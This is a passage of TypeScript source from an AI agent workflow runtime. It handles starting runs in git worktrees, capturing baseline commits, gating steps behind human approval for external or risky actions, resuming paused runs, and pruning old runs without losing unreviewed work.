        const byFolder = new Set(folders).size === folders.length;
        const members = repos.map((r, i) => ({
          name: byFolder ? folders[i] : r.name,
          projectPath: r.projectPath,
          worktreePath: r.worktreePath,
          branchName: branch,
        }));
        const linked = ensureCoordinatorSymlinkRoot(
          runId,
          members.map((m) => ({ name: m.name, worktreePath: m.worktreePath })),
        );
        if (!linked.ok) {
          return { ok: false, error: `Failed to build workspace worktree root: ${linked.error}` };
        }
        cwd = linked.rootPath;
        workspaceWorktrees = members;
      } else {
        cwd = repos[0].worktreePath;
        worktreeMeta = { worktreePath: repos[0].worktreePath, branchName: branch };
      }
      adopted = args.adoptWorktrees.batch ? 'batch' : true;
    } else if (args.runIn === 'worktree') {
      const forked = await this.forkWorktrees({
        projectPath: args.projectPath,
        name: args.worktreeName || branchSlugFromPrompt(args.userPrompt, flow.id),
        baseBranch: args.baseBranch,
        // Continuing a pushed branch: build on what origin has, so the push can add to it.
        preferRemote: !!args.continues,
        ...(args.continues && args.mergeRepos?.length ? { onlyRepos: args.mergeRepos } : {}),
        ...(args.workerId ? { workerId: args.workerId } : {}),
      });
      if (!forked.ok) return forked;
      if (forked.members) {
        // Workspace: a symlink farm at userData/coordinators/<runId> that
        // resolves to the new member worktrees.
        const linked = ensureCoordinatorSymlinkRoot(
          runId,
          forked.members.map((m) => ({ name: m.name, worktreePath: m.worktreePath })),
        );
        if (!linked.ok) {
          return { ok: false, error: `Failed to build workspace worktree root: ${linked.error}` };
        }
        cwd = linked.rootPath;
        workspaceWorktrees = forked.members;
        onlyPrRepos = forked.some === true;
      } else {
        cwd = forked.worktreePath;
        worktreeMeta = { worktreePath: forked.worktreePath, branchName: forked.branchName };
      }
    }

    // Continuing a pushed branch whose pull request no longer merges: start
    // the merge of the default branch here, so the run resolves it
    // (mergeOnConflict.ts). Before the baselines, which are HEAD either way.
    let userPrompt = args.userPrompt;
    if (args.continues && !adopted && (worktreeMeta || workspaceWorktrees)) {
      const places = workspaceWorktrees
        ? workspaceWorktrees.map((m) => ({ name: m.name, worktreePath: m.worktreePath, projectPath: m.projectPath }))
        : [{ name: basename(args.projectPath), worktreePath: worktreeMeta!.worktreePath, projectPath: args.projectPath }];
      // The pull request's repos come as the host names them; a repo
      // connected under another name is matched by its origin's address.
      const remotes = args.mergeRepos?.length
        ? await Promise.all(places.map(async (p) => ({ ...p, remote: await originOf(p.projectPath) })))
        : places;
      const { scoped, unmatched } = scopeMergePlaces(remotes, args.mergeRepos);
      if (unmatched) log('warn', 'flows', `${args.continues}: none of ${places.map((p) => p.name).join(', ')} matches its pull request's repos (${args.mergeRepos!.join(', ')}), so the default branch is checked in all of them.`);
      const merging = await mergeDefaultInto(
        await Promise.all(scoped.map(async (p) => ({ name: p.name, worktreePath: p.worktreePath, defaultBranch: await detectBaseBranchAsync(p.projectPath) }))),
        (gitArgs, at) => runGitAsync(gitArgs, at),
        { whenBehind: args.mergeWhenBehind === true },
      ).catch((err: unknown) => {
        log('warn', 'flows', `Couldn't check ${args.continues} for conflicts: ${String(err)}`);
        return { conflicts: [] as string[], merged: [] as string[] };
      });
      if (merging.merged.length) userPrompt += mergedNote(merging.merged);
      if (merging.conflicts.length) userPrompt += conflictNote(merging.conflicts);
    }

    // Make room before adding a new run — keeps the in-memory map bounded.
    this.pruneOldRuns();

    // Snapshot the current HEAD(s) so diff-kind artifacts can be
    // computed against them later (real `git diff` rather than trusting
    // the model's `<output name="diff">` text). Two shapes:
    //   - Single-repo run: one `baselineCommit` for the cwd.
    //   - Workspace run: cwd is a symlink farm that isn't itself a git
    //     repo, so we capture per-member baselines keyed by the same
    //     prefix `workspaceCommitStatus` uses, and the diff aggregates
    //     across members at extract time.
    let baselineCommit: string | undefined;
    let baselineCommitsByMember: Record<string, { path: string; commit: string }> | undefined;
    // Resolve the per-repo paths to capture baselines from:
    //   - Workspace + worktree: just-minted per-member worktrees (each
    //     starts at baseBranch HEAD, so the baseline IS that HEAD).
    //   - Workspace in-place: each member project's main tree.
    //   - Single project + worktree: the worktree directly.
    //   - Single project in-place: the project directly.
    const matchingWorkspaceInPlace =
      !workspaceWorktrees && this.getWorkspaces().find((w) => w.rootPath === cwd);
    // HEAD lookups are individually fast, but they're in the launch path —
    // keep them async (and parallel across members) so nothing here re-blocks
    // the main thread the async worktree work just freed up.
    const captureHead = async (
      key: string,
      repoPath: string,
    ): Promise<[string, { path: string; commit: string }] | null> => {
      const res = await runGitAsync(['rev-parse', 'HEAD'], repoPath);
      const commit = res.exitCode === 0 ? res.stdout.trim() : '';
      return commit ? [key, { path: repoPath, commit }] : null;
    };
    if (workspaceWorktrees) {
      const captured = (
        await Promise.all(workspaceWorktrees.map((m) => captureHead(m.name, m.worktreePath)))
      ).filter((x): x is NonNullable<typeof x> => !!x);
      if (captured.length > 0) baselineCommitsByMember = Object.fromEntries(captured);
    } else if (matchingWorkspaceInPlace) {
      const projectsById = new Map(this.getProjects().map((p) => [p.id, p]));
      const members = matchingWorkspaceInPlace.projectIds
        .map((pid) => projectsById.get(pid))
        .filter((p): p is NonNullable<typeof p> => !!p && !!p.path)
        .map((p) => ({ name: p.name, path: p.path }));
      const named = workspaceSymlinkNames(members);
      const captured = (
        await Promise.all(named.map(({ name, path: projPath }) => captureHead(name, projPath)))
      ).filter((x): x is NonNullable<typeof x> => !!x);
      if (captured.length > 0) baselineCommitsByMember = Object.fromEntries(captured);
    } else {
      const baselineCommitRes = await runGitAsync(['rev-parse', 'HEAD'], cwd);
      baselineCommit =
        baselineCommitRes.exitCode === 0
          ? baselineCommitRes.stdout.trim() || undefined
          : undefined;
    }

    const firstStep = flow.steps[0];
    // Preserve the historical first-step behavior: pause_before is an
    // between-steps checkpoint, while the worker external boundary also
    // applies before step one. The new capability only waives that boundary.
    // Step one gets the same two boundaries every later step gets. Routed
    // through `pauseReasonBeforeStep` rather than re-deriving them here, so a
    // risky first step can't slip through by being first — which is exactly
    // where a one-step exfiltration flow would put it. `pauseBefore` is still
    // excluded: it is a between-steps checkpoint and has no meaning before
    // the run has started.
    // What this run may do without asking: its launch's grant, and the steps
    // its manager always allows for this flow.
    const runGrant = [...new Set([...(args.externalActionGrant ?? []), ...(args.workerId ? this.standingGrants?.(args.workerId, flow.id) ?? [] : [])])];
    const firstPauseReason =
      pauseReasonBeforeStep(
        { workerId: args.workerId, allowExternalActions: args.allowExternalActions, externalActionRunGrant: runGrant, ...(args.trial ? { trial: true } : {}), ...(args.roleTools?.length ? { roleTools: args.roleTools, roleToolsCleared: args.roleToolsCleared === true } : {}) },
        { ...firstStep, pauseBefore: false },
      ) ?? null;
    const run: FlowRun = {
      id: runId,
      flowId: flow.id,
      flowSnapshot: flow,
      projectPath: cwd,
      userPrompt,
      conversationIds: {},
      artifacts: {},
      state: firstPauseReason
        ? { kind: 'paused', nextStepId: firstStep.id, reason: firstPauseReason }
        : { kind: 'running', currentStepId: firstStep.id },
      ...(firstPauseReason ? { pausedSteps: [{ stepId: firstStep.id, reason: firstPauseReason, at: Date.now() }] } : {}),
      createdAt: Date.now(),
      attempts: [],
      worktreePath: worktreeMeta?.worktreePath,
      branchName: worktreeMeta?.branchName,
      // A team piece has no base of its own: its changes are measured from
      // the baseline captured below, and it merges nowhere. A batch's shared
      // branch merges against the base the batch forked it from.
      baseBranch:
        adopted === 'batch'
          ? args.adoptWorktrees?.batch?.baseBranch
          : (worktreeMeta || workspaceWorktrees) && !adopted
            ? args.baseBranch?.trim() || undefined
            : undefined,
      sourceProjectPath:
        worktreeMeta || workspaceWorktrees || scratchRoot ? args.projectPath : undefined,
      ...(scratchRoot ? { scratchRoot: true } : {}),
      ...(onlyPrRepos ? { onlyPrRepos: true } : {}),
      ...(adopted ? { adoptedWorktree: adopted } : {}),
      baselineCommit,
      baselineCommitsByMember,
      workspaceWorktrees,
      parentOrchestrationId: args.parentOrchestrationId,
      orchestrationItemTitle: args.orchestrationItemTitle,
      ...(args.continues ? { continues: args.continues } : {}),
      scheduleId: args.scheduleId,
      scheduleName: args.scheduleName,
      chainDepth: args.chainDepth,
      chainParentRunId: args.chainParentRunId,
      workerId: args.workerId,
      ...(args.workerId ? { number: nextRunNumber(join(host().dataDir(), 'run-numbers.json'), args.workerId, this.runs.values()) } : {}),
      workerName: args.workerName,
      ...(args.team ? { team: args.team } : {}),
      ...(args.allowExternalActions && !args.trial ? { allowExternalActions: true } : {}),
      ...(args.trial ? { trial: true } : {}),
      ...(args.onlyReads ? { onlyReads: true } : {}),
      ...(args.roleTools?.length ? { roleTools: args.roleTools, ...(args.roleToolsCleared ? { roleToolsCleared: true } : {}) } : {}),
      ...(args.launchApproved ? { launchApproved: true } : {}),
      ...(runGrant.length ? { externalActionRunGrant: runGrant } : {}),
      ...(args.workerId && this.skipsCheckpoints?.(args.workerId) ? { skipCheckpoints: true } : {}),
      ...(args.trial || (args.workerId && this.readsOnlyWorker?.(args.workerId, cwd)) ? { readsOnly: true } : {}),
      ...(args.chrome ? { chrome: true } : {}),
      ...(args.unattended ? { unattended: true } : {}),
      ...(args.unattendedAllowedTools ? { unattendedAllowedTools: args.unattendedAllowedTools } : {}),
      title: args.title,
    };
    this.runs.set(runId, run);
    // Before the first update: a run that starts paused gives it back there.
    if (args.codePlace) {
      this.codePlaces?.move(args.codePlace, runId);
      this.lightPlaces?.move(args.codePlace, runId);
    }
    if (args.attachments && args.attachments.length > 0) {
      this.pendingAttachments.set(runId, args.attachments);
    }
    this.emitRunUpdate(run);
    // On disk from the first moment: a run started seconds before a restart
    // used to be lost outright, its batch item failed with no run left to
    // carry on, and a team stage written off with it.
    this.checkpoint(run);
    if (!firstPauseReason) void this.executeStep(runId, firstStep.id);
    return { ok: true, runId };
  }

  /// Evict oldest done/aborted runs once we exceed MAX_RETAINED_RUNS. We
  /// never touch runs in `running` or `paused` state since they're still
  /// active and the renderer is watching them. Also frees any per-step
  /// stream buffers that were tied to evicted runs and removes the
  /// run's on-disk checkpoint so the persistent store stays bounded too.
  ///
  /// A finished run whose worktree still holds work is exempt — either
  /// UNCOMMITTED CHANGES or commits that were never merged into the run's
  /// base branch. Gated on the same `runDirtyWorktrees` predicate `deleteRun`
  /// refuses on, so the two paths can never disagree about what counts as
  /// reviewed. The unmerged half matters most here: a run whose agent
  /// finished AND committed looks spotless to `git status`, and it is exactly
  /// that run whose branch is most worth keeping reachable.
  /// Do not "simplify" that conjunct away. Eviction never runs
  /// `git worktree remove` — `removeRunWorktrees` is reachable only from the
  /// explicit `deleteRun` path — so it is tempting to read this as harmless
  /// bookkeeping. It is not. Evicting drops the LAST HANDLE that can reach
  /// the tree: the in-memory run goes, `deleteRunFromDisk` takes the
  /// checkpoint so the next boot can't rehydrate it, and `checkoutRunLocally`
  /// resolves through `this.runs` and so can no longer find it. The files
  /// survive on disk with nothing in the product able to reach them — work
  /// the user never reviewed, orphaned silently, at launch time, with no
  /// prompt. The run stays retained and ages out normally once its work is
  /// committed or discarded.
  ///
  /// Accepted trade: if every retained run is dirty, `evictable` is empty and
  /// `this.runs` grows past the cap with nothing surfaced to the user.
  /// Unbounded memory beats silent loss of work nobody has looked at.
  ///
  /// Two independent buckets, not one pool: worker runs are produced on a
  /// cadence nobody is watching and would otherwise evict the runs a person
  /// actually launched, while themselves aging out faster than anyone gets
  /// back to them. See `MAX_RETAINED_WORKER_RUNS`.
  private pruneOldRuns(): void {
    const all = Array.from(this.runs.values());
    this.pruneBucket(
      all.filter((r) => !isWorkerRun(r)),
      FlowRuntimeImpl.MAX_RETAINED_RUNS,
    );
    this.pruneBucket(
      all.filter((r) => isWorkerRun(r)),
      FlowRuntimeImpl.MAX_RETAINED_WORKER_RUNS,
    );
  }

  /// Evict the oldest finished runs in one bucket back under `cap`. Split out
  /// of `pruneOldRuns` only so the two buckets can share it — the policy
  /// (what's evictable, in what order, what a victim takes with it) is
  /// documented on `pruneOldRuns` and unchanged.
  private pruneBucket(all: FlowRun[], cap: number): void {
    if (all.length < cap) return;
    const overflow = all.length - cap + 1;
    // Order by age FIRST, then check worktrees lazily oldest-first, stopping
    // the moment we have enough victims. Same result as filtering the whole
    // set and slicing — the eviction order is unchanged — but it doesn't pay
    // for answers it throws away.
    //
    // This matters because `runDirtyWorktrees` is `spawnSync` and this runs on
    // every `startRun`, blocking the main thread. `overflow` is almost always
    // 1, yet the filter used to stat all MAX_RETAINED_RUNS (50) runs: measured
    // at ~38ms for `git status` and ~32ms for `git rev-list` on a warm repo,
    // that was ~1.9s of frozen UI before the unmerged-commit check existed and
    // ~3.5s after. Walking lazily makes the common case one or two
    // invocations. The pathological case (every retained run holding work) is
    // unchanged, and is the starvation trade documented above.
    const evictable = all
      .filter(
        (r) =>
          r.state.kind === 'done' ||
          r.state.kind === 'aborted' ||
          r.state.kind === 'archived',
      )
      .sort((a, b) => a.createdAt - b.createdAt);
    const victims: FlowRun[] = [];
    for (const candidate of evictable) {
      if (victims.length >= overflow) break;
      if (this.runDirtyWorktrees(candidate).length === 0) victims.push(candidate);
    }
    for (const victim of victims) {
      this.runs.delete(victim.id);
      for (const convId of Object.values(victim.conversationIds)) {
        this.convIdToRun.delete(convId);
        this.lastConvCostUSD.delete(convId);
        this.convModel.delete(convId);
      }
      this.stepBuffers.delete(victim.id);
      this.diffSnapshots.delete(victim.id);
      this.pendingAttachments.delete(victim.id);
      this.retryFeedback.delete(victim.id);
      this.workerAnswerFeedback.delete(victim.id);
      // Sweep any retry counters keyed under this run's id.
      for (const key of this.retryCounts.keys()) {
        if (key.startsWith(`${victim.id}:`)) this.retryCounts.delete(key);
      }
      for (const key of this.ollamaConvStepKeys.keys()) {
        if (key.startsWith(`${victim.id}:`)) this.ollamaConvStepKeys.delete(key);
      }
      for (const key of this.reaskCounts.keys()) {
        if (key.startsWith(`${victim.id}:`)) this.reaskCounts.delete(key);
      }
      for (const key of this.pointerRejections.keys()) {
        if (key.startsWith(`${victim.id}:`)) this.pointerRejections.delete(key);
      }
      // Its last word in the all-time log first: a run restored from disk
      // whose line predates the pull request count has it written now.
      appendRunSummary(victim);
      deleteRunFromDisk(victim.id);
      clearAttachments(victim.id);
    }
  }

  /// Persist a checkpoint at meaningful boundaries — when a step
  /// completes (artifact extracted), when the run pauses, and when it
  /// reaches a terminal state. We DON'T persist on every internal
  /// transition (e.g. a step entering 'running'); mid-step crashes can't
  /// be safely resumed because the subprocess and its in-flight tool
  /// effects are gone. Resumption picks up from the LAST completed step.
  private checkpoint(run: FlowRun): void {
    saveRun(run);
  }

  listRuns(): FlowRun[] {
    return Array.from(this.runs.values()).sort((a, b) => b.createdAt - a.createdAt);
  }

  /// Ids of finished runs that still have work sitting in their worktree that
  /// nobody has looked at — uncommitted changes, or commits the run's base
  /// branch has never seen. Reuses the
  /// same `runDirtyWorktrees` predicate `deleteRun` gates its confirm on, so
  /// the sidebar can show that fact passively instead of only revealing it
  /// at the moment the user tries to destroy it.
  ///
  /// Deliberately `done`-only. A run that is still `running`/`watching`/
  /// `paused` is EXPECTED to have a dirty tree — flagging it would say
  /// nothing — and gating here keeps the git calls off active runs. Cost is
  /// bounded by MAX_RETAINED_RUNS (50) `git status --porcelain` invocations,
  /// run concurrently and asynchronously so the main thread keeps serving the
  /// UI while they resolve. The renderer refreshes this on window focus, so
  /// it must never block.
  ///
  /// Not attached to the FlowRun itself on purpose: runs are echoed back to
  /// the renderer wholesale by `emitRunUpdate`, and persisted by `saveRun`,
  /// so a computed field would be clobbered by the next update and would
  /// reload stale from disk. The renderer keeps this as a parallel map.
  async unreviewedDoneRunIds(): Promise<UUID[]> {
    // A worker's run on an everyday project is never "to review". Its
    // worktree is the disposable run root the file boundary points it at —
    // the folder itself stays read-only to the run, and what it made is filed
    // into the folder by Overcli when it finishes. The scratch files left in
    // the worktree are not work anyone merges, so counting them put every
    // finished run of a documents worker in the tray with nothing to review.
    const done = Array.from(this.runs.values()).filter(
      (r) => r.state.kind === 'done' && !isEverydayWorkerRun(r),
    );
    // Bounded fan-out, NOT `Promise.all` over the whole list. The comment
    // above used to say this was "bounded by MAX_RETAINED_RUNS (50) git
    // invocations", and that was true when a run meant one worktree. A
    // WORKSPACE run forks one worktree per member, so on a real install the
    // fifty retained runs came to 892 worktrees and up to ~1,800 concurrent
    // `git` spawns — a process storm that took tens of seconds to drain and
    // starved every other IPC (including the sidebar's) while it did.
    // Spawning them a few at a time is slower per call and far faster in
    // total, because the machine is no longer fighting itself.
    const dirty = await mapWithConcurrency(done, UNREVIEWED_SCAN_CONCURRENCY, (run) =>
      this.runIsDirtyAsync(run),
    );
    return done.filter((_, i) => dirty[i]).map((run) => run.id);
  }

  getRun(runId: UUID): FlowRun | null {
    return this.runs.get(runId) ?? null;
  }

  /// The full body of what a step produced, as the run pane picks it (its
  /// latest successful attempt, else the named artifact): the renderer only
  /// holds a capped copy, and copy/open want all of it.
  artifactBody(runId: UUID, stepId: string): string | null {
    const run = this.runs.get(runId);
    const step = run?.flowSnapshot.steps.find((s) => s.id === stepId);
    if (!run || !step) return null;
    const latest = [...run.attempts].reverse().find((a) => a.stepId === stepId && a.outcome === 'success');
    return (latest?.artifact ?? run.artifacts[step.output])?.body ?? null;
  }

  /// Check out a single-project flow branch in its main project and keep the
  /// flow conversation alive there. This must live in the runtime (rather
  /// than being two renderer IPC calls) so git checkout, session migration,
  /// run rebinding, persistence, and renderer notification form one action.
  checkoutRunLocally(args: {
    runId: UUID;
    commitSubject: string;
    commitBody?: string;
  }):
    | { ok: true; message: string; stashed: boolean; autoCommitted: boolean }
    | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    if (run.adoptedWorktree === true) {
      return { ok: false, error: "This run worked on its team task's branch — merge that from the team instead." };
    }
    if ((run.workspaceWorktrees?.length ?? 0) > 0) {
      return {
        ok: false,
        error: 'Use the per-project checkout actions for a workspace flow.',
      };
    }
    if (!run.worktreePath || !run.sourceProjectPath || !run.branchName) {
      if (run.checkedOutLocally) {
        return {
          ok: true,
          message: `Already checked out ${run.branchName ?? 'the flow branch'} in ${run.projectPath}.`,
          stashed: false,
          autoCommitted: false,
        };
      }
      return { ok: false, error: 'This run no longer has a flow worktree to check out.' };
    }

    const oldCwd = run.worktreePath;
    const result = checkoutWorktreeLocally({
      projectPath: run.sourceProjectPath,
      worktreePath: run.worktreePath,
      branchName: run.branchName,
      commitSubject: args.commitSubject,
      commitBody: args.commitBody,
    });
    if (!result.ok) return result;

    migrateRunClaudeSessions(run, oldCwd, run.sourceProjectPath);
    if (!rebindRunToLocalProject(run)) {
      return {
        ok: false,
        error: 'Checked out the branch, but could not rebind the flow run to the project.',
      };
    }
    this.checkpoint(run);
    this.emitRunUpdate(run);
    return result;
  }

  resumeRun(args: FlowRuntimeResumeArgs): { ok: true } | { ok: false; error: string } {
    return this.withWorkspaceAdoption(args.runId, () => this.resumeRunInner(args));
  }

  private resumeRunInner(args: FlowRuntimeResumeArgs): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    if (run.state.kind !== 'paused') {
      return { ok: false, error: `Run is not paused (state: ${run.state.kind}).` };
    }
    const pausedReason = run.state.reason;
    const nextStepId = run.state.nextStepId;

    // A hold stopped the run before its next step's gates were consulted
    // (see advanceAfterStep). Consult them now: pausing a batch and resuming
    // it must not walk a worker's run straight past an approval.
    if (pausedReason === 'held') {
      const idx = run.flowSnapshot.steps.findIndex((s) => s.id === nextStepId);
      const next = run.flowSnapshot.steps[idx];
      // A step that may be skipped decides that first, as it would have.
      if (next?.onlyIfChanged && idx > 0) {
        const prior = run.flowSnapshot.steps[idx - 1].id;
        run.state = { kind: 'running', currentStepId: prior };
        this.emitRunUpdate(run);
        void this.enterIfChanged(run.id, prior, next);
        return { ok: true };
      }
      const gate = next ? pauseReasonBeforeStep(run, next) : null;
      if (gate) {
        run.state = { kind: 'paused', nextStepId, reason: gate };
        notePause(run, nextStepId, gate);
        this.emitRunUpdate(run);
        this.checkpoint(run);
        return { ok: true };
      }
    }

    // Clicking Continue on an externalAction pause is an explicit, one-shot
    // approval for exactly the step that was paused — not a standing grant
    // for the rest of the run. Recorded before any resume path below
    // advances into that step; `onStepFinished` clears it once the step
    // completes, so it can never leak into a later, unapproved step.
    if (pausedReason === 'externalAction' || pausedReason === 'riskyStep') {
      run.externalActionApprovedStepId = nextStepId;
      // "For this run": the outside tools this step needed, approved for the
      // later steps that need only those. Never for a risky step: that's the
      // step's own words looking hostile, and each one is looked at.
      const step = run.flowSnapshot.steps.find((s) => s.id === nextStepId);
      const outside = args.forRun && pausedReason === 'externalAction' && step ? stepOutsideTools(step) : null;
      if (outside?.length) run.externalActionRunGrant = [...new Set([...(run.externalActionRunGrant ?? []), ...outside])];
      this.checkpoint(run);
    }

    // Gate override: on a FAILURE pause, `nextStepId` is the step that
    // failed (a rejecting reviewer, or a step whose on_fail is `pause`).
    // A plain Continue re-runs it — which loops forever when the failure
    // is a false negative (e.g. a reviewer that approved in a phrasing
    // the verdict gate didn't recognize). Override rolls the run FORWARD
    // past the failed step instead: its artifact is already recorded, so
    // `advanceAfterStep` hands that output to the next step (or finishes
    // the run / parks on a pause_before), exactly as if the step had
    // passed. Only meaningful for a failure pause — ignored otherwise.
    if (args.override && pausedReason === 'failure') {
      run.state = { kind: 'running', currentStepId: nextStepId };
      this.advanceAfterStep(args.runId, nextStepId);
      return { ok: true };
    }

    // Send back: what `on_fail: goto` does on its own, asked for by a person
    // once its retries are spent. The target step gets the failed step's
    // output as feedback (a reviewer's findings), and the budget starts again.
    if (args.sendBack) {
      if (pausedReason !== 'failure') return { ok: false, error: 'Only a run paused on a failed step can be sent back.' };
      const failed = run.flowSnapshot.steps.find((s) => s.id === nextStepId);
      const policy = failed?.onFail;
      if (!failed || policy?.action !== 'goto') {
        return { ok: false, error: `"${nextStepId}" doesn't hand its failures back to an earlier step. Retry it or skip it instead.` };
      }
      this.retryCounts.delete(`${args.runId}:${failed.id}`);
      this.retryFeedback.set(args.runId, {
        targetStepId: policy.target,
        fromStepId: failed.id,
        artifactName: run.artifacts[failed.output] ? failed.output : null,
        reason: args.sendBack.reason,
        attempt: 1,
        maxRetries: policy.maxRetries,
      });
      run.state = { kind: 'running', currentStepId: policy.target };
      this.emitRunUpdate(run);
      this.checkpoint(run);
      void this.executeStep(args.runId, policy.target);
      return { ok: true };
    }

    // Explicit artifact overrides always win — apply, then advance.
    if (args.editedArtifacts) {
      for (const [name, body] of Object.entries(args.editedArtifacts)) {
        const existing = run.artifacts[name];
        if (existing) {
          run.artifacts[name] = { ...existing, body, producedAt: Date.now() };
        }
      }
      this.advanceToStep(args.runId, nextStepId);
      return { ok: true };
    }

    // Pre-step pause where the user chatted with the prior participant:
    // round-trip a synthetic finalize prompt so the participant emits one
    // fresh <output> block reflecting the discussion, then advance. This
    // is async — we return ok immediately and emit state updates as the
    // finalize turn streams in.
    //
    // EXCEPTION: when the prior step's output is diff-kind, we DO NOT
    // finalize. The authoritative diff artifact is computed from the
    // worktree (see `onStepFinished` → `computeRunDiffForRun`), not from
    // the model's text. Re-prompting the implementer to "emit the FINAL
    // updated <output name="diff">" makes it interpret the request as
    // "go apply more file changes" — and with `acceptEdits` permission
    // it actually does, mutating the user's tree after they hit Continue.
    if (
      pausedReason === 'preStep' ||
      pausedReason === 'externalAction' ||
      pausedReason === 'riskyStep'
    ) {
      if (this.finalizingRuns.has(args.runId)) {
        // Continue already in flight — idempotent no-op.
        return { ok: true };
      }
      const priorParticipantKey = this.priorParticipantKey(args.runId, nextStepId);
      const priorStep = this.priorStep(args.runId, nextStepId);
      const priorIsDiff = priorStep ? detectArtifactKind(priorStep.output) === 'diff' : false;
      if (
        priorParticipantKey &&
        this.pauseChatHappened.has(priorParticipantKey) &&
        priorStep &&
        !priorIsDiff
      ) {
        this.pauseChatHappened.delete(priorParticipantKey);
        this.finalizingRuns.add(args.runId);
        run.pendingContinue = {
          priorStepId: priorStep.id,
          priorOutput: priorStep.output,
          startedAt: Date.now(),
        };
        this.emitRunUpdate(run);
        void this.finalizeAndAdvance(args.runId, nextStepId).finally(() => {
          this.finalizingRuns.delete(args.runId);
        });
        return { ok: true };
      }
      if (priorParticipantKey && this.pauseChatHappened.has(priorParticipantKey)) {
        // Diff-output prior step — clear the chat flag so we don't
        // accidentally trigger finalize on a future pause, then fall
        // through to advance directly.
        this.pauseChatHappened.delete(priorParticipantKey);
      }
    }

    // A same-step retry (failure/interruption/needs-input) consumes any chat
    // that happened during this pause as conversation context. Clear the
    // pre-step-finalize marker so it cannot leak into a later checkpoint on
    // this participant and trigger an unrelated synthetic finalize turn.
    if (
      pausedReason !== 'preStep' &&
      pausedReason !== 'externalAction' &&
      pausedReason !== 'riskyStep'
    ) {
      for (const key of Array.from(this.pauseChatHappened)) {
        if (key.startsWith(`${args.runId}:`)) this.pauseChatHappened.delete(key);
      }
    }

    // No chat happened (or it's a same-step retry) — advance directly.
    this.advanceToStep(args.runId, nextStepId);
    return { ok: true };
  }

  /// Rewind the run and re-execute starting at `stepId`, then roll forward
  /// through every later step in order. This is the user-facing "Re-run from
  /// this step" affordance — the one form of going BACKWARD the runtime
  /// allows at the user's request (vs. `on_fail.goto`, which is automatic).
  ///
  /// Why this exists: artifacts handed between steps are snapshotted at the
  /// moment each step finished, and downstream steps never re-read an
  /// upstream artifact once they've run. So editing `plan.md` (via hijack
  /// chat) while paused before `review` does nothing — `build` already
  /// consumed the old plan and won't re-run on its own. Re-running from
  /// `build` re-reads the now-updated `plan.md` and propagates it forward.
  ///
  /// Artifacts produced by steps BEFORE `stepId` are kept intact (they're
  /// this step's inputs). `stepId` and everything after it re-execute and
  /// overwrite their own outputs as they go. The worktree is NOT reverted —
  /// a re-run of a build/diff step continues editing from the current tree,
  /// same as `on_fail.goto`.
  ///
  /// Only valid from a settled state (paused / done / aborted). Refused
  /// while a step is actively running (it would race the live subprocess)
  /// or while the run is watching (archive it first).
  /// Projects added to this run's workspace since it launched, as
  /// `{ name, path }`. Empty for anything that isn't a workspace-worktree run.
  private pendingWorkspaceMembers(run: FlowRun): WorkspaceMemberRef[] {
    return pendingWorkspaceMembers(run, this.getWorkspaces(), this.getProjects());
  }

  /// Adopt those projects into the live run: a worktree each, a symlink in the
  /// run's root, and its own baseline.
  ///
  /// ADDITIVE ONLY, and that is the whole reason this is safe. Every diff the
  /// run has produced is measured from `baselineCommitsByMember`; existing
  /// entries are never touched, so nothing already measured moves. A member
  /// REMOVED from the workspace likewise keeps its worktree — dropping it
  /// would strand the diffs that cite it.
  ///
  /// Best-effort per member: a repo that fails to check out is logged and
  /// skipped rather than failing the resume, matching the launch path's
  /// tolerance for a partially-cleaned workspace.
  private async adoptWorkspaceMembers(run: FlowRun): Promise<void> {
    const pending = this.pendingWorkspaceMembers(run);
    if (pending.length === 0) return;
    const minted = run.workspaceWorktrees;
    if (!minted) return;

    const settings = this.getSettings();
    const branchPrefix = settings.agentBranchPrefix || 'agent/';
    // Reuse the run's existing branch name so an adopted repo lands on the
    // same branch as its siblings rather than inventing a second one.
    const agentName = minted[0].branchName.startsWith(branchPrefix)
      ? minted[0].branchName.slice(branchPrefix.length)
      : minted[0].branchName;

    for (const member of pending) {
      let baseBranch: string;
      if (run.baseBranch && (await baseBranchExistsAsync(member.path, run.baseBranch))) {
        baseBranch = run.baseBranch;
      } else {
        baseBranch = await detectBaseBranchAsync(member.path);
      }
      const created = await createWorktreeAsync({
        projectPath: member.path,
        agentName,
        baseBranch,
        branchPrefix,
      });
      if (!created.ok) {
        log('warn', 'flows', `Could not adopt ${member.name} into run ${run.id}: ${created.error}`);
        continue;
      }
      minted.push({
        name: member.name,
        projectPath: member.path,
        worktreePath: created.worktreePath,
        branchName: created.branchName,
      });
      const head = await runGitAsync(['rev-parse', 'HEAD'], created.worktreePath);
      const commit = head.exitCode === 0 ? head.stdout.trim() : '';
      if (commit) {
        run.baselineCommitsByMember = {
          ...(run.baselineCommitsByMember ?? {}),
          [member.name]: { path: created.worktreePath, commit },
        };
      }
      log('info', 'flows', `Adopted ${member.name} into run ${run.id} at ${created.worktreePath}`);
    }

    // Rebuild the farm from the FULL member list — this reconciles by
    // removing symlinks it doesn't recognize, so a partial list would unlink
    // the members the run has been working in.
    const linked = ensureCoordinatorSymlinkRoot(
      run.id,
      minted.map((m) => ({ name: m.name, worktreePath: m.worktreePath })),
    );
    if (!linked.ok) {
      log('warn', 'flows', `Could not relink run ${run.id}'s workspace root: ${linked.error}`);
    }
    this.emitRunUpdate(run);
    this.checkpoint(run);
  }

  /// The "workspace grew" banner's action: adopt the pending members and
  /// nothing else. Resume and re-run already do this on their way through
  /// (`withWorkspaceAdoption`), but a paused run the user is CHATTING with
  /// never reaches either — and chatting is exactly what people do when a
  /// step stalls on a repo that isn't there. This gives them the worktree
  /// without also advancing the run, so the participant can be asked to look
  /// again in the same pause.
  ///
  /// Returns the member names actually adopted; a repo that failed to check
  /// out is logged and skipped by `adoptWorkspaceMembers`, so a short list
  /// back means some member didn't make it.
  async adoptPendingWorkspaceMembers(
    runId: UUID,
  ): Promise<{ ok: true; adopted: string[] } | { ok: false; error: string }> {
    const run = this.runs.get(runId);
    if (!run) return { ok: false, error: `Run ${runId} not found.` };
    // Adoption rebuilds the symlink farm, and the farm IS a running step's
    // cwd — reconciling it out from under a live subprocess would yank
    // directories the step has open. Settled states only, same rule
    // `rerunFromStep` enforces.
    if (run.state.kind === 'running') {
      return { ok: false, error: 'Wait for the current step to settle before adding projects.' };
    }
    const pending = this.pendingWorkspaceMembers(run);
    if (pending.length === 0) return { ok: true, adopted: [] };
    const before = new Set((run.workspaceWorktrees ?? []).map((m) => m.projectPath));
    const key = `adopt:${randomUUID()}`;
